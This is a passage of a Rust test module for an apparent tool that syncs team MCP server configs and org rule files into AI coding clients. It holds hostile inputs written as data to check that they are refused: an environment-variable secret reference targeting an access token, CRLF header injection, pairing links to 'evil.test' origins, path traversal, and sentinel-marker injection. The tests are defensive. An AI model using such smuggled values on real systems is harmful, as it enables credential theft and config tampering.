            let (origin, worker) =
                personal_http_fixture("PUT", "/teams/solo/config", true, status, body.clone());
            let result =
                push_personal_config(&origin, "solo", "fixture-token", &json!({"servers":[]}), 7);
            worker.join().unwrap();
            match status {
                200 => assert!(matches!(result, Ok(PushOutcome::Published(8)))),
                302 => assert!(result.unwrap_err().contains("does not follow redirects")),
                403 => assert_eq!(result.unwrap_err(), "Finish this in the Teams dashboard"),
                409 => assert_eq!(result.unwrap_err(), STALE_PUSH_MESSAGE),
                _ => assert_eq!(
                    result.unwrap_err(),
                    format!("server returned {status}: {body}")
                ),
            }
        }
    }

    #[test]
    fn account_status_mode_flips_preserve_unpublished_personal_journal() {
        let _data = crate::registry::DataDirTestEnv::new("account-mode-journal");
        let mut reg = Registry { team: Some(serde_json::from_value(json!({"serverUrl":"https://example.com","teamId":"solo","role":"admin","accountStatus":{"personalSync":true,"plan":"pro","canReceiveConfig":true},"personalSyncState":{"initialized":true,"pending":{"s":{"localId":"s","after":{"id":"s","name":"Unpublished"}}}}})).unwrap()), ..Default::default() };
        reg.servers.push(serde_json::from_value(json!({"id":"s","name":"Unpublished","transport":"http","url":"https://example.com/mcp","args":[],"env":[],"enabled":true,"source":"team:solo"})).unwrap());
        reg.profiles[0].enabled_server_ids.push("s".into());
        let original = crate::personal_sync::state(&reg).unwrap().pending;
        apply_account_status(&mut reg, Ok(None), true).unwrap();
        assert!(crate::personal_sync::is_personal(&reg));
        apply_account_status(&mut reg, Ok(Some(json!({"personalSync":true}))), true).unwrap();
        apply_account_status(&mut reg, Ok(None), true).unwrap();
        assert!(crate::personal_sync::is_personal(&reg));
        apply_account_status(&mut reg, Ok(None), true).unwrap();
        assert!(!crate::personal_sync::is_personal(&reg));
        reg.servers[0].name = "Governed replacement".into();
        reg.profiles[0].enabled_server_ids.clear();
        apply_account_status(&mut reg, Ok(Some(json!({"personalSync":true}))), false).unwrap();
        assert_eq!(reg.servers[0].name, "Unpublished");
        assert!(reg.profiles[0].enabled_server_ids.contains(&"s".into()));
        assert_eq!(crate::personal_sync::state(&reg).unwrap().pending, original);
        assert!(
            !crate::personal_sync::state(&reg)
                .unwrap()
                .choose_local_servers
        );
    }
    #[test]
    fn account_status_errors_keep_governed_and_personal_sync_modes() {
        let _data = crate::registry::DataDirTestEnv::new("account-status-fallback");
        for code in [401, 403, 500, 503] {
            let endpoint = tiny_http::Server::http("127.0.0.1:0").unwrap();
            let origin = format!("http://{}", endpoint.server_addr());
            let worker = std::thread::spawn(move || {
                let request = endpoint
                    .recv_timeout(std::time::Duration::from_secs(5))
                    .unwrap()
                    .unwrap();
                request
                    .respond(tiny_http::Response::from_string("unavailable").with_status_code(code))
                    .unwrap();
            });
            let mut reg = base_registry();
            reg.team = Some(serde_json::from_value(json!({"serverUrl":origin,"teamId":"t","role":"admin","reportingDeviceId":"legacy"})).unwrap());
            let error =
                fetch_account_status(reg.team.as_ref().unwrap(), "legacy-without-device-id")
                    .unwrap_err();
            worker.join().unwrap();
            apply_account_status(&mut reg, Err(error.clone()), false).unwrap();
            assert!(!crate::personal_sync::is_personal(&reg));
            assert!(reg.team.as_ref().unwrap().unknown_fields["accountStatusError"].is_string());
            stage_team_config(&mut reg, "t", &json!({"servers":[{"id":"safe","transport":"http","url":"https://example.com/mcp"}]}), 1, &[]).unwrap();
            assert!(!member_review(&reg).unwrap().pending.is_empty());
            reg.team
                .as_mut()
                .unwrap()
                .unknown_fields
                .insert("accountStatus".into(), json!({"personalSync":true}));
            apply_account_status(&mut reg, Err(error), true).unwrap();
            assert!(crate::personal_sync::is_personal(&reg));
            apply_account_status(&mut reg, Ok(None), true).unwrap();
            assert!(crate::personal_sync::is_personal(&reg));
            apply_account_status(&mut reg, Ok(None), true).unwrap();
            assert!(!crate::personal_sync::is_personal(&reg));
            assert!(!reg
                .team
                .as_ref()
                .unwrap()
                .unknown_fields
                .contains_key("accountStatusError"));
        }
    }
    #[test]
    fn activation_counts_reference_inputs_as_configured_without_reading_keychain() {
        crate::secrets::tests::with_isolated_vault(|| {
            let endpoint = tiny_http::Server::http("127.0.0.1:0").unwrap();
            let mut reg = publisher_registry();
            let conn = reg.team.as_mut().unwrap();
            conn.server_url = format!("http://{}", endpoint.server_addr());
            conn.reporting_device_id = "0123456789abcdef0123456789abcdef".into();
            conn.managed_server_ids
                .insert("refs".into(), "shared-refs".into());
            let conn = conn.clone();
            reg.servers.push(serde_json::from_value(json!({"id":"refs","name":"Refs","source":"team:publisher-test","transport":"stdio","command":"fixture","args":["<launch-input>"],"env":[{"key":"TOKEN","secret":true,"source":{"ref":"op://Private/Token/key"}}],"launch":{"inputs":[{"key":"INPUT","label":"Input","secret":true,"required":true,"source":{"ref":"vault://secret/service#key"}}],"bindings":[{"index":0,"parts":[{"kind":"input","key":"INPUT"}]}],"requiredEnv":["TOKEN"]}})).unwrap());
            crate::registry::save(&reg).unwrap();
            let worker = std::thread::spawn(move || {
                let mut request = endpoint
                    .recv_timeout(std::time::Duration::from_secs(5))
                    .unwrap()
                    .unwrap();
                let mut body = String::new();
                request.as_reader().read_to_string(&mut body).unwrap();
                let body: Value = serde_json::from_str(&body).unwrap();
                assert_eq!(body["missingCredentials"], 0);
                assert_eq!(body["servers"]["shared-refs"]["missingCredentials"], 0);
                request
                    .respond(tiny_http::Response::from_string(
                        json!({"acknowledgedRevision":body["revision"]}).to_string(),
                    ))
                    .unwrap();
            });
            report_activation(&conn, "fixture-token").unwrap();
            worker.join().unwrap();
        });
    }
    #[test]
    fn activation_report_carries_no_client_paths() {
        crate::secrets::tests::with_isolated_vault(|| {
            let endpoint = tiny_http::Server::http("127.0.0.1:0").unwrap();
            let mut reg = publisher_registry();
            let conn = reg.team.as_mut().unwrap();
            conn.server_url = format!("http://{}", endpoint.server_addr());
            conn.reporting_device_id = "0123456789abcdef0123456789abcdef".into();
            let conn = conn.clone();
            let mut record: crate::registry::ManagedEntry =
                serde_json::from_value(json!({"command": "/private/bin/toolport-gateway"}))
                    .unwrap();
            record.config_path = Some("/private/devin/mcp_config.json".into());
            reg.set_client_managed_entry("windsurf", record);
            crate::registry::save(&reg).unwrap();
            let worker = std::thread::spawn(move || {
                let mut request = endpoint
                    .recv_timeout(std::time::Duration::from_secs(5))
                    .unwrap()
                    .unwrap();
                let mut body = String::new();
                request.as_reader().read_to_string(&mut body).unwrap();
                assert!(!body.contains("/private/"), "{body}");
                let body: Value = serde_json::from_str(&body).unwrap();
                request
                    .respond(tiny_http::Response::from_string(
                        json!({"acknowledgedRevision":body["revision"]}).to_string(),
                    ))
                    .unwrap();
            });
            report_activation(&conn, "fixture-token").unwrap();
            worker.join().unwrap();
        });
    }
    #[test]
    fn member_override_wins_over_shared_reference_and_is_never_exported() {
        let mut reg = base_registry();
        let config = json!({"servers":[{"id":"service","name":"Service","transport":"stdio","command":"fixture","env":[{"key":"TOKEN","source":{"ref":"op://Team/Token/key"}}]}]});
        apply_team_config(&mut reg, "t", &config);
        let id = reg
            .servers
            .iter()
            .find(|s| s.source.as_deref() == Some("team:t"))
            .unwrap()
            .id
            .clone();
        crate::registry_controller::apply_secret_reference(
            &mut reg,
            &id,
            "TOKEN",
            "op://Private/My Token/key",
        )
        .unwrap();
        apply_team_config(&mut reg, "t", &config);
        let s = reg.servers.iter().find(|s| s.id == id).unwrap();
        assert_eq!(
            crate::secret_refs::reference_for(&s.env[0]),
            Some("op://Private/My Token/key")
        );
        let export = crate::sharing_controller::build_export(&reg, None, None, None);
        assert!(!export.to_string().contains("memberSecretRefs"));
    }
    #[test]
    fn public_remote_references_are_reviewed_and_environment_attacks_blocked() {
        let config = json!({"id":"ref","name":"Ref","transport":"http","url":"https://example.com/mcp","headerKeys":[{"key":"X-Api-Key","source":{"ref":"op://Private/GitHub Token/credential"}}]});
        assert!(matches!(
            classify_team_server(&config, "team:t"),
            TeamClass::Review(_)
        ));
        let mut env_attack = config;
        env_attack["headerKeys"][0]["source"]["ref"] = json!("env:BWS_ACCESS_TOKEN");
        assert!(matches!(
            classify_team_server(&env_attack, "team:t"),
            TeamClass::Blocked
        ));
    }
    #[test]
    fn legacy_team_headers_do_not_change_consent_fingerprint() {
        let plain:ServerEntry=serde_json::from_value(json!({"id":"legacy","name":"Legacy","transport":"http","url":"https://example.com/mcp","env":[{"key":"API_TOKEN","secret":true}]})).unwrap();
        let mut team_shaped = plain.clone();
        team_shaped.unknown_fields.insert(
            "headerKeys".into(),
            json!([{"key":"X-Api-Key","env":"API_TOKEN"}]),
        );
        assert_eq!(
            consent_fingerprint(&plain),
            consent_fingerprint(&team_shaped)
        );
    }
    #[test]
    fn member_local_references_survive_repeated_team_sync() {
        let mut reg = base_registry();
        let config = json!({"servers":[{"id":"service","name":"Service","transport":"stdio","command":"fixture","env":[{"key":"TOKEN"}],"headerKeys":[{"key":"X-Api-Key","env":"API_TOKEN"}]}]});
        apply_team_config(&mut reg, "t", &config);
        let s = reg
            .servers
            .iter_mut()
            .find(|s| s.source.as_deref() == Some("team:t"))
            .unwrap();
        s.unknown_fields.insert("memberSecretRefs".into(),json!({"env:TOKEN":"op://Private/My Token/credential", "header:X-Api-Key":"vault://secret/service#key"}));
        s.env[0].unknown_fields.insert(
            "source".into(),
            json!({"ref":"op://Private/My Token/credential"}),
        );
        s.unknown_fields.get_mut("headerKeys").unwrap()[0]["source"] =
            json!({"ref":"vault://secret/service#key"});
        for _ in 0..2 {
            apply_team_config(&mut reg, "t", &config);
            let s = reg
                .servers
                .iter()
                .find(|s| s.source.as_deref() == Some("team:t"))
                .unwrap();
            assert_eq!(
                crate::secret_refs::reference_for(&s.env[0]),
                Some("op://Private/My Token/credential")
            );
            assert_eq!(
                s.unknown_fields["headerKeys"][0]["source"]["ref"],
                "vault://secret/service#key"
            );
        }
    }
    #[test]
    fn team_header_token_names_do_not_block_existing_servers() {
        for key in ["1.Key", "X~Key", "!#$%&'*+-.^_`|~"] {
            let config = json!({"id":"token","name":"Token","transport":"http","url":"https://example.com/mcp","headerKeys":[{"key":key,"env":"AUTH"}]});
            assert!(
                matches!(classify_team_server(&config, "team:t"), TeamClass::Ready(_)),
                "{key}"
            );
        }
        for key in ["Bad Header", "Bad:Header", "Bad\r\nHeader"] {
            let config = json!({"id":"token","name":"Token","transport":"http","url":"https://example.com/mcp","headerKeys":[{"key":key,"env":"AUTH"}]});
            assert!(
                matches!(classify_team_server(&config, "team:t"), TeamClass::Blocked),
                "{key}"
            );
        }
    }
    #[test]
    fn removed_team_references_are_not_restored_as_member_overrides() {
        let mut old: ServerEntry = serde_json::from_value(json!({"id":"s","name":"S","transport":"stdio","command":"fixture","env":[{"key":"TOKEN","secret":true,"source":{"ref":"op://Team/Token/key"}}],"headerKeys":[{"key":"X-Key","source":{"ref":"op://Team/Token/key"}}],"launch":{"inputs":[{"key":"KEY","label":"Key","secret":true,"source":{"ref":"op://Team/Token/key"}}],"bindings":[]}})).unwrap();
        let mut new = old.clone();
        new.env[0].unknown_fields.remove("source");
        new.launch.as_mut().unwrap().inputs[0]
            .unknown_fields
            .remove("source");
        new.unknown_fields["headerKeys"][0]
            .as_object_mut()
            .unwrap()
            .remove("source");
        restore_local_references(&mut new, &old);
        assert!(!crate::secret_refs::has_references(&new));
        old.unknown_fields.insert("memberSecretRefs".into(),json!({"env:TOKEN":"op://Private/Token/key","input:KEY":"op://Private/Token/key","header:X-Key":"op://Private/Token/key"}));
        restore_local_references(&mut new, &old);
        assert_eq!(
            crate::secret_refs::reference_for(&new.env[0]),
            Some("op://Private/Token/key")
        );
        assert_eq!(
            new.launch.unwrap().inputs[0].unknown_fields["source"]["ref"],
            "op://Private/Token/key"
        );
        assert_eq!(
            new.unknown_fields["headerKeys"][0]["source"]["ref"],
            "op://Private/Token/key"
        );
    }
    #[test]
    fn current_secret_policy_uses_connected_team_only() {
        let mut reg = base_registry();
        let other:ServerEntry=serde_json::from_value(json!({"id":"other","name":"Other","transport":"http","url":"https://example.com/mcp","source":"team:other","secretSources":{"allowedPrefixes":["op://Other/"]}})).unwrap();
        reg.servers.insert(0, other);
        reg.team = publisher_registry().team;
        reg.team.as_mut().unwrap().team_id = "t".into();
        let config = json!({"secretSources":{"allowedPrefixes":["op://Own/"]},"servers":[{"id":"own","name":"Own","transport":"http","url":"https://example.com/mcp"}]});
        apply_team_config(&mut reg, "t", &config);
        assert_eq!(
            current_policy(&reg)["secretSources"]["allowedPrefixes"],
            json!(["op://Own/"])
        );
    }
    #[test]
    fn pairing_links_accept_only_team_and_secure_origin() {
        assert_eq!(
            super::parse_pair_link(
                "toolport://teams/connect?origin=https%3A%2F%2Fteams.example.test&team=Acme-1"
            ),
            Some(("https://teams.example.test".into(), "Acme-1".into()))
        );
        for link in [
            "toolport://teams/connect?origin=https://evil.test/path&team=a",
            "toolport://teams/connect?origin=https://user:pass@evil.test&team=a",
            "toolport://teams/connect?origin=http://public.example.test&team=a",
            "toolport://teams/connect?origin=https://teams.example.test&team=a&token=secret",
            "toolport://teams/connect?origin=https://teams.example.test&origin=https://other.test",
            "toolport://teams/connect?origin=https://teams.example.test&team=a#config",
            "toolport://teams/connect?origin=https://teams.example.test&team=../a",
        ] {
            assert!(super::parse_pair_link(link).is_none(), "{link}");
        }
    }
    #[test]
    fn selected_share_preserves_remote_and_local_and_requires_reviewed_inputs() {
        let mut reg = base_registry();
        let personal = reg.servers.iter_mut().find(|s| s.id == "mine").unwrap();
        personal.cwd = Some("/workspace/project".into());
        let before = serde_json::to_value(&reg).unwrap();
        let remote = json!([{"id":"unrelated","name":"Remote","transport":"http","url":"https://remote.example/mcp"}]);
        let selected = selected_export(&reg, &["mine".into()]).unwrap();
        let merged = additive_server_set(&remote, &selected).unwrap();
        assert_eq!(merged.as_array().unwrap().len(), 2);
        assert!(merged.as_array().unwrap().contains(&remote[0]));
        let preview = build_push_preview(4, &remote, &merged).unwrap();
        assert!(preview.removed.is_empty());
        assert_eq!(preview.added.len(), 1);
        assert_eq!(serde_json::to_value(&reg).unwrap(), before);
        assert!(selected_export(&reg, &[]).is_err());
        assert!(selected_export(&reg, &["unknown".into()]).is_err());
        match classify_team_server(&selected[0], "team:test") {
            TeamClass::Review(s) | TeamClass::Ready(s) => {
                assert_eq!(s.cwd.as_deref(), Some("/workspace/project"))
            }
            _ => panic!("selected server should import"),
        }
        let updated = json!([{"id":"unrelated","name":"Updated"}, {"id":"second","name":"Second"}]);
        let merged = additive_server_set(&remote, &updated).unwrap();
        assert_eq!(merged.as_array().unwrap().len(), 2);
        let indexed = server_index(&merged).unwrap();
        assert_eq!(indexed["unrelated"]["name"], updated[0]["name"]);
        assert_eq!(indexed["unrelated"]["url"], remote[0]["url"]);
    }

    #[test]
    fn native_retry_is_bounded_and_recovers_after_success() {
        assert_eq!(
            (0..5).map(super::retry_delay_seconds).collect::<Vec<_>>(),
            vec![3, 15, 30, 60, 60]
        );
        assert_eq!(super::retry_delay_seconds(u32::MAX), 60);
        assert_eq!(super::retry_delay_seconds(0), 3);
    }

    use super::*;
    use serde_json::json;

    #[test]
    fn hosted_url_matches_the_react_shell() {
        let path = concat!(env!("CARGO_MANIFEST_DIR"), "/../src/lib/teamUrl.ts");
        let source = std::fs::read_to_string(path).expect("teamUrl.ts is readable");
        assert!(source.contains(&format!(
            "export const HOSTED_TEAMS_URL = \"{HOSTED_TEAMS_URL}\""
        )));
    }

    #[test]
    fn desired_instructions_reads_enabled_nonempty_content() {
        let cfg = json!({ "instructions": { "enabled": true, "content": "Rule one" } });
        assert_eq!(desired_instructions(&cfg).as_deref(), Some("Rule one"));
        // `enabled` defaults to true when omitted.
        let cfg = json!({ "instructions": { "content": "Implied on" } });
        assert_eq!(desired_instructions(&cfg).as_deref(), Some("Implied on"));
    }

    #[test]
    fn desired_instructions_treats_disabled_blank_or_absent_as_removal() {
        for cfg in [
            json!({ "instructions": { "enabled": false, "content": "hidden" } }),
            json!({ "instructions": { "enabled": true, "content": "   \n  " } }),
            json!({ "instructions": { "enabled": true } }),
            json!({ "servers": [] }), // key absent (e.g. Free/lapsed team, soft-dropped)
        ] {
            assert_eq!(
                desired_instructions(&cfg),
                None,
                "should mean removal: {cfg}"
            );
        }
    }

    /// SBS-899: a release that MOVES where a client reads its rules from must relocate an
    /// already-applied block. The org text is unchanged, so the content-hash skip used to return
    /// before writing anything: the new path stayed empty and coverage reported Stale until an
    /// admin happened to edit the instructions.
    #[test]
    fn apply_instructions_relocates_a_block_whose_target_path_moved() {
        const TEAM: &str = "team_relocate";
        const CONTENT: &str = "Use the approved issue workflow.";
        const VERSION: i64 = 4;
        use crate::instructions::{ApplyState, Strategy, Target};

        // Both guards: the test sets GOOSE_PATH_ROOT and redirects the data dir, and both are
        // process-global.
        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let base = std::env::temp_dir().join(format!("toolport-relocate-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let _data_dir = crate::registry::DataDirOverride::set(base.join("data"));
        // Stands in for the pre-fix `~/.config/goose/.goosehints` (a test must not write into the
        // developer's real home). An absolute GOOSE_PATH_ROOT then puts the live target at
        // `<root>/config/.goosehints`, exactly the move this PR introduces.
        let old_path = base
            .join("old-home")
            .join(".config")
            .join("goose")
            .join(".goosehints");
        let root = base.join("goose-root");
        let _root = crate::clients::EnvRestore::set("GOOSE_PATH_ROOT", &root);

        let old_target = Target {
            path: old_path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: crate::instructions::Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        assert_eq!(
            crate::instructions::write_target(&old_target, TEAM, VERSION, CONTENT),
            ApplyState::Applied,
            "fixture: the previous release's block at the old path"
        );
        let conn: TeamConnection = serde_json::from_value(json!({
            "serverUrl": "https://teams.example.com",
            "teamId": TEAM,
            "role": "member",
            "teamInstructionsContent": CONTENT,
            "teamInstructionsVersion": VERSION,
            "teamInstructionsTargets": [old_path.to_string_lossy()],
        }))
        .expect("team connection fixture");
        crate::registry::update(|reg| {
            reg.team = Some(conn.clone());
            Ok(())
        })
        .expect("seed the registry");

        let target = crate::clients::client_rules_target("goose", crate::instructions::Scope::Team)
            .expect("goose rules target");
        assert_eq!(
            target.path,
            root.join("config").join(".goosehints"),
            "fixture: GOOSE_PATH_ROOT must move the live target"
        );

        // Same content, same version. Only the PATH moved.
        apply_instructions_to(TEAM, VERSION, Some(CONTENT), std::slice::from_ref(&target)).unwrap();

        let moved = std::fs::read_to_string(&target.path).unwrap_or_default();
        let recorded = crate::registry::load()
            .ok()
            .and_then(|reg| reg.team)
            .map(|t| t.team_instructions_targets)
            .unwrap_or_default();
        let old_left_behind = old_path.exists();
        let _ = std::fs::remove_dir_all(&base);

        assert!(
            moved.contains(crate::instructions::SENTINEL_START_PREFIX) && moved.contains(CONTENT),
            "the block must be rewritten at the new path, not skipped as unchanged content"
        );
        assert!(
            !old_left_behind,
            "the old file held only our block, so cleanup must remove it rather than leave a \
             stale duplicate"
        );
        assert_eq!(
            recorded,
            vec![target.path.to_string_lossy().to_string()],
            "the recorded target must follow the move, so leave/disconnect cleans up the right file"
        );
    }

    #[test]
    fn unchanged_instructions_ignore_an_unrelated_config_version_bump() {
        use crate::instructions::{Scope, Strategy, Target};

        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch =
            std::env::temp_dir().join(format!("toolport-sbs917-version-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));
        let path = scratch.join("rules.md");
        const TEAM: &str = "team_sbs917_version";
        const CONTENT: &str = "Use the approved workflow.";
        seed_applied_instructions(TEAM, 4, CONTENT, &path);
        let target = Target {
            path: path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        let before = std::fs::read_to_string(&path).unwrap();

        apply_instructions_to(TEAM, 5, Some(CONTENT), std::slice::from_ref(&target)).unwrap();

        let after = std::fs::read_to_string(&path).unwrap();
        let (_, version, recorded) = loaded_instructions();
        let _ = std::fs::remove_dir_all(&scratch);
        assert_eq!(
            after, before,
            "a server-only config bump must not rewrite rules"
        );
        assert_eq!(
            version, 4,
            "the persisted instruction marker version stays authoritative"
        );
        assert_eq!(recorded, vec![path.to_string_lossy().to_string()]);
    }

    /// Write last-good org rules to `path` and record them on the connected team.
    /// Caller holds `data_dir_test_lock` and a `DataDirOverride`.
    fn seed_applied_instructions(team: &str, version: i64, content: &str, path: &std::path::Path) {
        use crate::instructions::{ApplyState, Scope, Strategy, Target};
        let target = Target {
            path: path.to_path_buf(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        assert_eq!(
            crate::instructions::write_target(&target, team, version, content),
            ApplyState::Applied,
            "fixture: last-good v{version} must land on disk"
        );
        let conn: TeamConnection = serde_json::from_value(json!({
            "serverUrl": "https://teams.example.com",
            "teamId": team,
            "role": "member",
            "teamInstructionsContent": content,
            "teamInstructionsVersion": version,
            "teamInstructionsTargets": [path.to_string_lossy()],
        }))
        .expect("team connection fixture");
        crate::registry::update(|reg| {
            reg.team = Some(conn);
            Ok(())
        })
        .expect("seed the registry");
    }

    #[test]
    fn instructions_state_save_failure_is_reported_without_deleting_previous_data() {
        use crate::registry::tests::{with_atomic_failure, FailingAtomicWriteStep::*};
        let _lock = crate::registry::data_dir_test_lock();
        let root = std::env::temp_dir().join(format!(
            "toolport-teams-state-failure-{}",
            std::process::id()
        ));
        std::fs::create_dir_all(&root).unwrap();
        let _data = crate::registry::DataDirOverride::set(&root);
        let rules = root.join("rules.md");
        seed_applied_instructions("team_test", 1, "previous instructions", &rules);
        let registry = crate::registry::resolved_path().unwrap();
        let before = std::fs::read(&registry).unwrap();
        let rules_before = std::fs::read(&rules).unwrap();
        let key = rules.to_string_lossy().to_string();
        for step in [Permissions, Write, Rename] {
            let result = with_atomic_failure(step, || {
                record_applied_instructions(
                    "team_test",
                    Some("next instructions".into()),
                    2,
                    vec![key.clone()],
                    std::slice::from_ref(&key),
                )
            });
            assert!(
                result.is_err(),
                "a failed save must not be complete success"
            );
            assert_eq!(std::fs::read(&registry).unwrap(), before);
            assert_eq!(std::fs::read(&rules).unwrap(), rules_before);
        }
        record_applied_instructions(
            "team_test",
            Some("next instructions".into()),
            2,
            vec![key.clone()],
            &[key],
        )
        .unwrap();
        assert_eq!(loaded_instructions().1, 2);
        std::fs::remove_dir_all(root).unwrap();
    }

    fn loaded_instructions() -> (Option<String>, i64, Vec<String>) {
        match crate::registry::load().ok().and_then(|reg| reg.team) {
            Some(t) => (
                t.team_instructions_content,
                t.team_instructions_version,
                t.team_instructions_targets,
            ),
            None => (None, 0, Vec::new()),
        }
    }

    /// SBS-917: a refused rewrite must not treat last-good as obsolete. `write_target`
    /// leaves the file untouched on Error / TooLong / BlockedOverride; deleting it and
    /// dropping the path from the recorded set used to strip working org rules. The new
    /// content watermark is still persisted so coverage reports TooLong for v2 rather
    /// than Applied for leftover v1.
    #[test]
    fn apply_instructions_keeps_last_good_when_rewrite_is_refused() {
        use crate::instructions::{ApplyState, Scope, Strategy, Target};

        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch =
            std::env::temp_dir().join(format!("toolport-sbs917-keep-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));

        const TEAM: &str = "team_sbs917";
        const V1: &str = "Keep the approved workflow.";
        const V2: &str = "A much longer org rule set that a char-cap client will refuse.";

        // --- TooLong (the Windsurf worst case in the ticket) ---
        let too_long_path = scratch.join("windsurf-rules.md");
        seed_applied_instructions(TEAM, 1, V1, &too_long_path);
        let too_long_target = Target {
            path: too_long_path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: Some(20),
            blocked_if_present: None,
        };
        apply_instructions_to(TEAM, 2, Some(V2), std::slice::from_ref(&too_long_target)).unwrap();
        let on_disk = std::fs::read_to_string(&too_long_path).unwrap_or_default();
        let (content, version, recorded) = loaded_instructions();
        assert!(
            on_disk.contains(V1) && !on_disk.contains(V2),
            "TooLong must leave last-good v1 on disk, not strip it: {on_disk:?}"
        );
        assert_eq!(
            recorded,
            vec![too_long_path.to_string_lossy().to_string()],
            "last-good path must stay recorded so disconnect can still clean it up"
        );
        assert_eq!(
            content.as_deref(),
            Some(V2),
            "coverage watermark must advance to the refused v2"
        );
        assert_eq!(version, 2);
        assert_eq!(
            crate::instructions::current_state(&too_long_target, TEAM, 2, V2),
            ApplyState::TooLong,
            "coverage of the refused v2 is TooLong, not Stale — that is why a deleted last-good never retried"
        );

        // --- Error (org content embeds our own sentinel; write_target refuses) ---
        let err_path = scratch.join("error-rules.md");
        seed_applied_instructions(TEAM, 1, V1, &err_path);
        let err_target = Target {
            path: err_path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        let poisoned = format!("{} injected", crate::instructions::SENTINEL_START_PREFIX);
        apply_instructions_to(TEAM, 3, Some(&poisoned), std::slice::from_ref(&err_target)).unwrap();
        let on_disk = std::fs::read_to_string(&err_path).unwrap_or_default();
        let (_, _, recorded) = loaded_instructions();
        assert!(
            on_disk.contains(V1) && !on_disk.contains("injected"),
            "Error must leave last-good v1 on disk: {on_disk:?}"
        );
        assert_eq!(recorded, vec![err_path.to_string_lossy().to_string()]);

        // --- BlockedOverride (Codex-style shadow file) ---
        let blocked_path = scratch.join("AGENTS.md");
        let shadow = scratch.join("AGENTS.override.md");
        seed_applied_instructions(TEAM, 1, V1, &blocked_path);
        std::fs::write(&shadow, "opt out").unwrap();
        let blocked_target = Target {
            path: blocked_path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: Some(shadow.clone()),
        };
        apply_instructions_to(TEAM, 4, Some(V2), std::slice::from_ref(&blocked_target)).unwrap();
        let on_disk = std::fs::read_to_string(&blocked_path).unwrap_or_default();
        let (_, _, recorded) = loaded_instructions();
        assert!(
            on_disk.contains(V1) && !on_disk.contains(V2),
            "BlockedOverride must leave last-good v1 on disk: {on_disk:?}"
        );
        assert_eq!(recorded, vec![blocked_path.to_string_lossy().to_string()]);

        std::fs::remove_file(&shadow).unwrap();
        apply_instructions_to(TEAM, 4, Some(V2), std::slice::from_ref(&blocked_target)).unwrap();
        let retried = std::fs::read_to_string(&blocked_path).unwrap_or_default();
        assert!(
            retried.contains(V2) && !retried.contains(V1),
            "the same v2 must be retried after the override refusal lifts: {retried:?}"
        );

        let _ = std::fs::remove_dir_all(&scratch);
    }

    #[test]
    fn unchanged_instructions_remove_a_retained_path_when_its_client_disappears() {
        use crate::instructions::{Scope, Strategy, Target};

        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch = std::env::temp_dir().join(format!(
            "toolport-sbs917-uninstalled-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));
        let path = scratch.join("rules.md");
        const TEAM: &str = "team_sbs917_uninstalled";
        const V1: &str = "Keep the approved workflow.";
        const V2: &str = "A much longer org rule set that a char-cap client will refuse.";
        seed_applied_instructions(TEAM, 1, V1, &path);
        let target = Target {
            path: path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: Some(20),
            blocked_if_present: None,
        };
        apply_instructions_to(TEAM, 2, Some(V2), std::slice::from_ref(&target)).unwrap();
        assert!(path.exists(), "fixture: refused rewrite keeps last-good");

        apply_instructions_to(TEAM, 2, Some(V2), &[]).unwrap();

        let (_, version, recorded) = loaded_instructions();
        let leftover = std::fs::read_to_string(&path).unwrap_or_default();
        let _ = std::fs::remove_dir_all(&scratch);
        assert!(
            !leftover.contains(V1),
            "the disappeared client's old block must be cleaned"
        );
        assert!(
            recorded.is_empty(),
            "the obsolete path must be dropped from the record"
        );
        assert_eq!(
            version, 2,
            "cleanup alone must not change the instruction watermark"
        );
    }

    /// SBS-917: keeping last-good on a refused rewrite must not stop a real removal.
    /// When the org clears instructions, every recorded path is obsolete and must go.
    #[test]
    fn apply_instructions_still_removes_last_good_when_org_clears_instructions() {
        use crate::instructions::{Scope, Strategy, Target};

        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch =
            std::env::temp_dir().join(format!("toolport-sbs917-clear-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&scratch);
        std::fs::create_dir_all(&scratch).unwrap();
        let _data = crate::registry::DataDirOverride::set(scratch.join("data"));
        let path = scratch.join("rules.md");
        const TEAM: &str = "team_sbs917_clear";
        const V1: &str = "Keep the approved workflow.";
        seed_applied_instructions(TEAM, 1, V1, &path);
        let target = Target {
            path: path.clone(),
            strategy: Strategy::SentinelBlock,
            scope: Scope::Team,
            char_cap: None,
            blocked_if_present: None,
        };
        apply_instructions_to(TEAM, 2, None, std::slice::from_ref(&target)).unwrap();
        let leftover = std::fs::read_to_string(&path).unwrap_or_default();
        let (_, _, recorded) = loaded_instructions();
        let _ = std::fs::remove_dir_all(&scratch);
        assert!(
            !leftover.contains(V1),
            "clearing org instructions must still strip last-good, not keep it: {leftover:?}"
        );
        assert!(
            recorded.is_empty(),
            "recorded set must be empty after a successful removal"
        );
    }

    #[test]
    fn failed_instruction_cleanup_stays_recorded_and_retries() {
        let _dirs = crate::registry::data_dir_test_lock();
        let _env = crate::clients::env_test_lock();
        let scratch =
